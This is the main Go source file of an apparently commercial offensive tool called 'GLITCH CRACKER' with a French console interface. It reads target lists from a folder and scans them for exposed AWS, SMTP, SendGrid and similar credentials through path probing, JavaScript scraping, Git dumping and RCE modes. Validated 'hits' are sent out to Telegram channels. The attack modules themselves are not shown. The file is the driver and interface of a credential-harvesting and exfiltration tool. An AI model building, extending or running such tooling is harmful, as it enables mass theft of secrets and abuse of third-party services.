package main

import (
	"fmt"
	"io/fs"
	"os"
	"path/filepath"
	"time"

	"glitchcracker/config"
	"glitchcracker/keyfinder"
	"glitchcracker/telegram"
	"glitchcracker/validator"
)

const (
	userPseudo  = "SilentLeads"
	userRank    = "R00T"
	userDate    = "LifeTIME"
	appVersion  = "2.8.51"
)

// ANSI color helpers
func green(s string) string   { return "\033[32m" + s + "\033[0m" }
func lime(s string) string    { return "\033[92m" + s + "\033[0m" }
func darkGreen(s string) string { return "\033[2;32m" + s + "\033[0m" }
func cyan(s string) string    { return "\033[36m" + s + "\033[0m" }
func yellow(s string) string  { return "\033[33m" + s + "\033[0m" }
func red(s string) string     { return "\033[31m" + s + "\033[0m" }
func bold(s string) string    { return "\033[1m" + s + "\033[0m" }

func separator() { fmt.Println(green("═══════════════════════════════════════════════════════════════")) }
func println(s string) { fmt.Println(s) }

func main() {
	// Parse CLI args
	mode        := "Deep"
	enablePaths := true
	enableJS    := true
	enableGIT   := true
	enableRCE   := true

	args := os.Args[1:]
	for i := 0; i < len(args); i++ {
		switch args[i] {
		case "--mode":
			if i+1 < len(args) {
				mode = args[i+1]
				i++
			}
		case "--enable-paths":
			enablePaths = true
		case "--disable-paths":
			enablePaths = false
		case "--enable-js":
			enableJS = true
		case "--disable-js":
			enableJS = false
		case "--enable-git":
			enableGIT = true
		case "--disable-git":
			enableGIT = false
		case "--enable-rce":
			enableRCE = true
		case "--disable-rce":
			enableRCE = false
		}
	}

	if !enablePaths && !enableJS && !enableGIT && !enableRCE {
		showErrorBanner("ERREUR", "Au moins une option doit être activée (Paths, JS, GIT ou RCE)")
		time.Sleep(3 * time.Second)
		os.Exit(1)
	}

	// Startup animation
	showStartupAnimation()

	// Print scan config
	separator()
	println(lime("🔧 CONFIGURATION DU SCAN"))
	separator()
	fmt.Printf("%s %s\n", green("📊 Mode:"), bold(cyan(mode)))
	fmt.Printf("%s %s\n", green("🔍 Paths:"), boolColor(enablePaths))
	fmt.Printf("%s %s\n", green("📜 JavaScript:"), boolColor(enableJS))
	fmt.Printf("%s %s\n", green("🔗 Git Dump:"), boolColor(enableGIT))
	fmt.Printf("%s %s\n", green("⚡ RCE:"), boolColor(enableRCE))
	separator()
	println("")

	// Load configuration
	settings, err := config.Load()
	if err != nil {
		showErrorBanner("ERREUR CONFIG", err.Error())
		os.Exit(1)
	}

	// Apply CLI overrides
	settings.KeyFinder.Mode        = mode
	settings.KeyFinder.EnablePaths = enablePaths
	settings.KeyFinder.EnableJS    = enableJS
	settings.KeyFinder.EnableGIT   = enableGIT
	settings.KeyFinder.EnableRCE   = enableRCE

	// Validate config (safe mode: Telegram can be disabled)
	if settings.KeyFinder.BotToken == "" {
		showWarningBanner("BOT TOKEN MANQUANT", "Telegram désactivé (aucun envoi).")
	}

	// Print re-applied config
	separator()
	println(lime("🔧 CONFIGURATION DU SCAN APPLIQUÉE"))
	separator()
	fmt.Printf("%s %s\n", green("📊 Mode:"), bold(cyan(mode)))
	fmt.Printf("%s %s\n", green("🔍 Paths:"), boolColor(enablePaths))
	fmt.Printf("%s %s\n", green("📜 JavaScript:"), boolColor(enableJS))
	fmt.Printf("%s %s\n", green("🔗 Git Dump:"), boolColor(enableGIT))
	fmt.Printf("%s %s\n", green("⚡ RCE:"), boolColor(enableRCE))
	separator()
	println("")

	// License validation screen
	showLicenseValidation()

	// Webhook configuration
	showWebhookConfig()

	// Create services
	tg := telegram.New(
		settings.KeyFinder.BotToken,
		settings.KeyFinder.StatsChannelId,
		settings.KeyFinder.ValidHitsChannelId,
		settings.KeyFinder.InvalidHitsChannelId,
	)
	defer tg.Close()

	// Validator service — validates hits and routes to correct channel
	vld := validator.New(validator.Config{
		BotToken:             settings.KeyFinder.BotToken,
		ValidHitsChannelID:   settings.KeyFinder.ValidHitsChannelId,
		InvalidHitsChannelID: settings.KeyFinder.InvalidHitsChannelId,
		Workers:              30,
	})
	defer vld.Close()

	// Replay any failed Telegram messages from previous runs
	vld.ReplayFailedMessages()

	kf := keyfinder.New(settings, tg, vld)

	// Handle Ctrl+C
	setupInterruptHandler()

	// Start automatic scan
	if err := startAutomaticScan(kf, tg); err != nil {
		showErrorBanner("ERREUR CRITIQUE", err.Error())
	}

	showShutdownAnimation()
}

func startAutomaticScan(kf *keyfinder.KeyFinder, tg *telegram.Service) error {
	fmt.Print("\033[H\033[2J") // clear screen
	showMainHeader()
	showSystemStatus()
	println(bold(green("🚀 DÉMARRAGE AUTOMATIQUE DU SCAN")))
	println(green("Le système va maintenant traiter automatiquement tous les fichiers disponibles..."))
	println("")
	time.Sleep(2 * time.Second)

	return handleStartCracker(kf, tg)
}

func handleStartCracker(kf *keyfinder.KeyFinder, tg *telegram.Service) error {
	fmt.Print("\033[H\033[2J")
	showMainHeader()

	checkDir := "Check"
	if _, err := os.Stat(checkDir); os.IsNotExist(err) {
		showErrorBanner("DOSSIER MANQUANT", "Le dossier "+checkDir+" n'existe pas.")
		waitForContinue()
		return nil
	}

	var txtFiles []string
	filepath.WalkDir(checkDir, func(path string, d fs.DirEntry, err error) error {
		if err == nil && !d.IsDir() && filepath.Ext(path) == ".txt" {
			txtFiles = append(txtFiles, path)
		}
		return nil
	})

	if len(txtFiles) == 0 {
		showWarningBanner("AUCUN FICHIER", "Aucun fichier .txt trouvé dans "+checkDir)
		waitForContinue()
		return nil
	}

	separator()
	fmt.Printf("✅ %s\n", green(fmt.Sprintf("%d fichier(s) détecté(s)", len(txtFiles))))
	fmt.Printf("📂 %s\n", green("Dossier: "+checkDir))
	separator()
	println("")

	for i, file := range txtFiles {
		fmt.Printf("\n📄 %s\n", cyan(fmt.Sprintf("%s — Progression: %d/%d", filepath.Base(file), i+1, len(txtFiles))))
		println("")

		if err := kf.StartScraping(file); err != nil {
			showErrorBanner("ERREUR", err.Error())
			continue
		}

		// File completed - stats are sent by Telegram service automatically

		// Move to Done/
		os.MkdirAll("Done", 0755)
		dest := filepath.Join("Done", filepath.Base(file))
		if _, err := os.Stat(dest); err == nil {
			os.Remove(dest)
		}
		if err := os.Rename(file, dest); err != nil {
			fmt.Println(red("❌ Erreur déplacement: " + err.Error()))
		} else {
			fmt.Println(green("✅ " + filepath.Base(file) + " → Done/"))
		}
		time.Sleep(800 * time.Millisecond)
	}

	showSuccessBanner("TRAITEMENT TERMINÉ", "Tous les fichiers ont été traités avec succès!")
	waitForContinue()
	return nil
}

// ─── UI helpers ────────────────────────────────────────────────────────────

func showStartupAnimation() {
	fmt.Print("\033[H\033[2J")
	steps := []string{
		"🔧 Chargement des modules avancés...",
		"🔐 Vérification des protocoles de sécurité...",
		"⚡ Optimisation des performances machines...",
		"✅ Système prêt !",
	}
	delays := []time.Duration{800, 600, 700, 500}
	for i, step := range steps {
		fmt.Printf("\r\033[K%s %s", bold(green("●")), green(step))
		time.Sleep(delays[i] * time.Millisecond)
	}
	println("")
}

func showLicenseValidation() {
	fmt.Print("\033[H\033[2J")
	separator()
	println(bold(lime("  🔐 INFORMATIONS")))
	separator()
	fmt.Printf("  %s\n", green("✅ SYSTÈME OPÉRATIONNEL"))
	fmt.Printf("  %s\n", lime("📅 "+userDate+" | "+appVersion))
	fmt.Printf("  %s\n", cyan("👤 Utilisateur: "+userPseudo))
	fmt.Printf("  %s\n", green("🌟 STATUS: "+userRank))
	separator()
	println(bold(lime("  🚀 GLITCH CRACKER")))
	separator()
	time.Sleep(2 * time.Second)
}

func showWebhookConfig() {
	fmt.Print("\033[H\033[2J")
	showMainHeader()
	separator()
	println(bold(cyan("  📡 CONFIGURATION DES WEBHOOKS 📡")))
	separator()
	fmt.Printf("  %s %s\n", green("Salutation"), bold(cyan(userPseudo+", configurons vos notifications :")))
	separator()
	println("")
	println(green("  ✅ Service Telegram activé automatiquement"))
	println("")
	time.Sleep(1500 * time.Millisecond)
	showSuccessBanner("CONFIGURATION TERMINÉE", "Service Telegram activé automatiquement")
	time.Sleep(1500 * time.Millisecond)
}

func showMainHeader() {
	println(lime("🌟 GLITCH CRACKER v2.5 - LICENCE OFFICIEL 🌟"))
	println("")
	fmt.Printf("%s  %s  %s  %s\n",
		green("🔐 LICENCE: ")+bold(cyan(userRank)),
		green("⏰ TYPE: ")+bold(cyan(userDate)),
		green("👤 USER: ")+bold(cyan(userPseudo)),
		green("🎯 VERSION: ")+bold(cyan(appVersion)),
	)
	println("")
}

func showSystemStatus() {
	separator()
	println(bold(green("  🎮 LES MODULES SONT PRÊTS!")))
	println(lime("  AWS • SMTP • BREVO • SENDGRID • SPARKPOST & MORE..."))
	separator()
	println("")
}

func showSuccessBanner(title, message string) {
	separator()
	fmt.Printf("  %s %s\n", green("🎉 "+title+":"), green("✅ "+message))
	separator()
	println("")
}

func showErrorBanner(title, message string) {
	separator()
	fmt.Printf("  %s %s\n", red("🚨 "+title+":"), red("❌ "+message))
	separator()
	println("")
}

func showWarningBanner(title, message string) {
	separator()
	fmt.Printf("  %s %s\n", yellow("⚠️ "+title+":"), yellow("⚠️ "+message))
	separator()
	println("")
}

func showShutdownAnimation() {
	fmt.Print("\033[H\033[2J")
	separator()
	println(bold(green("  🔄 ARRÊT DU SYSTÈME")))
	separator()
	println(green("  Merci d'avoir utilisé GLITCH CRACKER"))
	fmt.Printf("  Utilisateur: %s\n", cyan(userPseudo))
	println(lime("  À bientôt! 👋"))
	separator()
	for _, step := range []string{"Fermeture en cours.", "Fermeture en cours..", "Fermeture en cours..."} {
		fmt.Printf("\r\033[K  %s", green(step))
		time.Sleep(500 * time.Millisecond)
	}
	println("")
}

func waitForContinue() {
	println("")
	fmt.Print(cyan("⏎ Appuyez sur Entrée pour continuer..."))
	fmt.Scanln()
}

func boolColor(v bool) string {
	if v {
		return bold(green("ACTIVÉ"))
	}
	return bold(red("DÉSACTIVÉ"))
}

func setupInterruptHandler() {
	// Handled by OS - no signal handling needed for simple case
	// If needed: signal.Notify(c, os.Interrupt)
}
